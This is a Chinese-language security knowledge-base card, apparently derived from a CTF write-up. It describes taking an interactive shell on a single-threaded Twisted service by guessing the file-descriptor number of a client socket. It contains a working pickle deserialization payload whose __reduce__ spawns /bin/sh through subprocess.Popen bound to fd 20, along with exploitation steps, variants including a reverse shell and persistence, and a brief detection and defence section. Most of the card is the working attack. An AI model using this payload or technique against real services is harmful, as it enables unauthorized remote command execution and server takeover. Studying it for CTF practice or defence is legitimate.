---
id: ctf-web-twisted-popen-fd-guess-socket-interactive-shell
title: 单进程异步服务 fd 顺序分配猜 fd：RCE 后 subprocess.Popen 的 stdio 传整数 fd 20 把 /bin/sh 接到 20 个并发连接之一的 socket 上拿交互式 shell
type: scenario
domain: ctf
path: ctf/web
technique: single-process-async-popen-fd-guess-socket-interactive-shell
tags:
- python
- fd
- subprocess
- popen
- twisted
- socket
- interactive-shell
- rce
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1349
  verified_at: '2026-12-17T07:52:45+08:00'
  notes: 已对照原文全文核对：Popen 的 std{in,out,err} 可传整数 fd、Twisted 单线程异步同进程 fd 顺序分配、假设并发<20 先建 20 条连接使服务端新 20 个 fd 中必含 fd 20、Exploit.__reduce__ 返回 (subprocess.Popen, ((/bin/sh,), 0, None, fd, fd, fd))、逐连接发垃圾数据让原服务器出错关连接后与 /bin/sh 交互，均与原文一致；原文无 CVE、无版本，未设 affected_versions；domain=ctf 与 path=ctf/web 首段一致；原文出处链接（CTF writeup）未入卡。
url: /docs/ctf/web/ctf-web-twisted-popen-fd-guess-socket-interactive-shell/
draft: false
kb_aliases:
- Popen fd 猜测拿 shell
- Twisted 单线程 fd 猜 socket
- subprocess.Popen stdio fd 重定向 socket
- fd 20 交互式 shell
- 异步服务 fd 顺序分配
---

## 一句话结论

Twisted 这类单进程单线程异步服务在同进程内为所有连接服务，文件描述符按顺序分配：拿到命令执行后，先用客户端连开 20 个并发连接（服务端因此新开 20 个 fd，其中一个必为 20），再让 `subprocess.Popen` 以 `(('/bin/sh',), 0, None, fd, fd, fd)` 把子进程 stdin/stdout/stderr 直接 dup2 到 fd 20（即某个连接的服务端 socket），shell 的交互就直接落在其中一条连接上；对 20 条连接逐一发垃圾数据让原协议解析出错并关闭连接，剩下的那条即可与 `/bin/sh` 交互。

## 原理

- **`subprocess.Popen` 的 std{in,out,err} 参数可传整数 fd**：传文件描述符整数时，子进程在 exec 前对其 `dup2` 到 0/1/2（传 `Popen(..., 0, None, fd, fd, fd)` 即 stdin=stdout=stderr=该 fd）。于是子进程所有读写都落在这个 fd 指向的 socket 上。
- **Twisted 单线程异步模型的 fd 数量可预测**：所有客户端连接都在同一服务器进程、同一线程内处理；每来一条连接就在该进程中打开一个新的 socket fd。
- **fd 按顺序分配**：新连接依次拿到递增最小的空闲 fd。原文假设目标并发连接少于 20 个：客户端主动建立 20 个到服务器的连接 → 服务器进程新开 20 个 fd（比如从 5 开始，5~24）→ 其中必有一条连接的服务端 socket 恰好是 fd 20。这个 fd 属于哪条客户端连接未知，所以需要“猜”。
- **为什么能白捡交互式 shell**：无需知道 fd 与连接的对应关系——payload 一律指向 fd 20；若 fd 20 存在并是某条已建立连接的服务端 socket，`/bin/sh` 的 stdio 就接上了它。
- **收尾：把原协议连接让给 shell**：子进程 dup2 了该 socket，但 Twisted 原连接仍持有它并把收到的数据当协议内容解析。对全部 20 条连接发送垃圾数据，命中的那条会被原协议解析器报错、服务器主动关闭连接（释放其对该 socket 的引用）；此时 socket 只剩 `/bin/sh` 使用，即可交互。

## 触发条件

- 已在目标进程取得命令执行，且可以调用 `subprocess.Popen`（如 pickle `__reduce__` 返回 `subprocess.Popen`）。
- 目标服务为单进程、单线程事件循环（如 Twisted）并在同一进程内为所有连接服务；线程/多进程模型会让 fd 分配不可预测、多连接不在同进程。
- 服务端并发连接数可控且足够少（原文假设 < 20），能使连续 20 次连接中必含 fd 20；若 fd 20 已被占（服务启动早/其它 fd）则换号重试或失败。
- 攻击端能同时保持 20 条并发连接并收发。

## 利用步骤

1. 从客户端先建立 20 条到目标端口的 TCP 连接并保持（不要关闭），使服务器进程连续新开 20 个 socket fd。
2. 构造 payload：`class Exploit(object): def __reduce__(self): fd = 20; return (subprocess.Popen, (('/bin/sh',), 0, None, fd, fd, fd))`，`base64.b64encode(cPickle.dumps(Exploit()))` 发出（走同样可触发反序列化的入口，例如 AuthToken 头）。
3. 依次检查 20 条连接是否有提示符/输出；对每条连接发送垃圾数据，原协议解析出错的那条会被服务器关闭。
4. 在该已关闭原协议连接的 socket 上继续收发，即与 `/bin/sh` 交互。

## PoC

```python
import cPickle
import subprocess
import base64

class Exploit(object):
    def __reduce__(self):
        fd = 20
        return (subprocess.Popen,
                (('/bin/sh',), # args
                 0,            # bufsize
                 None,         # executable
                 fd, fd, fd   # std{in,out,err}
                 ))

print base64.b64encode(cPickle.dumps(Exploit()))
```

```text
# 出 payload 前先连 20 条 TCP 保持；
# 发送 payload 后逐条发垃圾数据，被端断开/变交互的那条就是 shell
```

## 变体与关联

- 前一步 RCE 原语见 [[web-python-deserialization-auth-token-header-pickle-loads-before-hmac-rce]]。
- 同类“拿到输出/恢复交互”卡：[[ctf-web-shell-captured-output-fd-tty-recovery]]（已捕获命令输出后用 fd/tty 恢复交互 shell）。
- 变体：fd 号可调（20 只是假设并发 <20）；不追求交互时可直接 `Popen` 反弹 shell；`Popen` 的 stdio 也可指向 `/proc/self/fd/N` 或已打开的日志文件做持久化。
- 边界：目标服务多线程/多进程、连接由 fork 后的子进程服务、或 fd 号区间不可控时该方法失效。

## 检测与防御

- 检测：服务进程异常出现 `subprocess.Popen` 起的 `/bin/sh`；同一源 IP 短时间建立大量并发连接后某些连接被服务端异常关闭；协议解析错误的半开连接后出现 shell 字节流。
- 防御：根本上是修掉命令执行入口（不可信数据不进 `pickle.loads`）；子进程降权/关 cgroup、禁用 exec；文件描述符不泄漏给子进程（`close_fds=True` 是默认，但显式传 stdio fd 绕过了它）。
